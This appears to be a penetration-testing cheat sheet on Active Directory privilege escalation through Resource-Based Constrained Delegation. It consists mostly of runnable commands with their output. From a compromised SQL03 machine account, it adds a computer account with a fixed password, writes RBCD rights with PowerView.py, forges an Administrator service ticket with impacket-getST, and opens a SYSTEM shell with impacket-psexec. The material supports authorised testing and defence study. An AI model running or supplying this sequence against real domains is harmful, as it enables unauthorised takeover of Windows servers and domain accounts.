### Table Of Content

1. [Resource-based constrained (RBCD)](#resource-based-constrained-rbcd)

### Resource-based constrained (RBCD)

**Scenario:** You have identified a SQL injection vulnerability in a web application, allowing you to compromise a user with `SeImpersonatePrivilege`. Leveraging **Resource-Based Constrained Delegation (RBCD)** attacks, you can escalate privileges to become an Administrator.

Using PowerView.py, perform the following steps to achieve privilege escalation:

- Retrieve information about the MachineAccountQuota property.
- Create a computer account (e.g., POC113)
- Set the object ACL for the targeted account with RBCD rights.

```powershell
└─$ export KRB5CCNAME=ticket.ccache
└─$ proxychains4 -q powerview domain.local/SQL03\$@10.10.10.10 --no-pass -k -ns 10.10.10.10
[2024-01-17 21:15:43] LDAP Signing NOT Enforced!
(LDAP)-[10.10.10.10]-[DOMAIN\SQL03$]
PV > Get-Domain -Properties ms-DS-MachineAccountQuota
ms-DS-MachineAccountQuota     : 10
(LDAP)-[10.10.10.10]-[DOMAIN\SQL03$]
PV > Add-DomainComputer -ComputerName POC113 -ComputerPass Password123
[2024-01-17 21:17:16] Successfully added machine account POC113$ with password Password123.
(LDAP)-[10.10.10.10]-[DOMAIN\SQL03$]
PV > Add-DomainObjectAcl -TargetIdentity SQL03 -PrincipalIdentity POC113 -Rights RBCD
[2024-01-17 21:17:23] Found principal identity dn CN=POC113,CN=Computers,DC=domain,DC=local
[2024-01-17 21:17:23] Found target identity dn CN=SQL03,OU=SQL Servers,OU=Servers,OU=Domain,DC=domain,DC=local
[2024-01-17 21:17:23] Adding rbcd privilege to SQL03
[2024-01-17 21:17:24] Delegation rights modified succesfully!
[2024-01-17 21:17:24] CN=POC113,CN=Computers,DC=domain,DC=local can now impersonate users on SQL03$ via S4U2Proxy
```

- Check for the presence of **POC113** within the value of the `msDS-AllowedToActOnBehalfOfOtherIdentity` property

```cs
(LDAP)-[10.10.10.10]-[DOMAIN\SQL03$]
PV > Get-DomainComputer SQL03 -Properties * -ResolveSIDs
...
msDS-AllowedToActOnBehalfOfOtherIdentity     : DOMAIN\POC113$
...
```

- Use `impacket-getST` to request a Service Ticket and save it as ccache with `-impersonate` Administrator.

```cs
└─$ unset KRB5CCNAME
└─$ proxychains4 -q impacket-getST domain.local/POC113\$:'Password123' -spn CIFS/SQL03.domain.local -impersonate Administrator -dc-ip 10.10.10.10
Impacket v0.10.0 - Copyright 2022 SecureAuth Corporation

[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating Administrator
[*] 	Requesting S4U2self
[*] 	Requesting S4U2Proxy
[*] Saving ticket in Administrator.ccache
```

- Obtain a shell using `impacket-psexec`

```cs
└─# KRB5CCNAME=Administrator.ccache proxychains4 -q impacket-psexec Administrator@SQL03.DOMAIN.LOCAL -k -no-pass
Impacket v0.10.0 - Copyright 2022 SecureAuth Corporation

[*] Requesting shares on SQL03.DOMAIN.LOCAL.....
[*] Found writable share ADMIN$
[*] Uploading file fLujQQds.exe
[*] Opening SVCManager on SQL03.DOMAIN.LOCAL.....
[*] Creating service aSVZ on SQL03.DOMAIN.LOCAL.....
[*] Starting service aSVZ.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.14393]
(c) 2016 Microsoft Corporation. All rights reserved.

C:\Windows\system32> whoami
nt authority\system
```

**References**
- https://www.thehacker.recipes/a-d/movement/kerberos/delegations/rbcd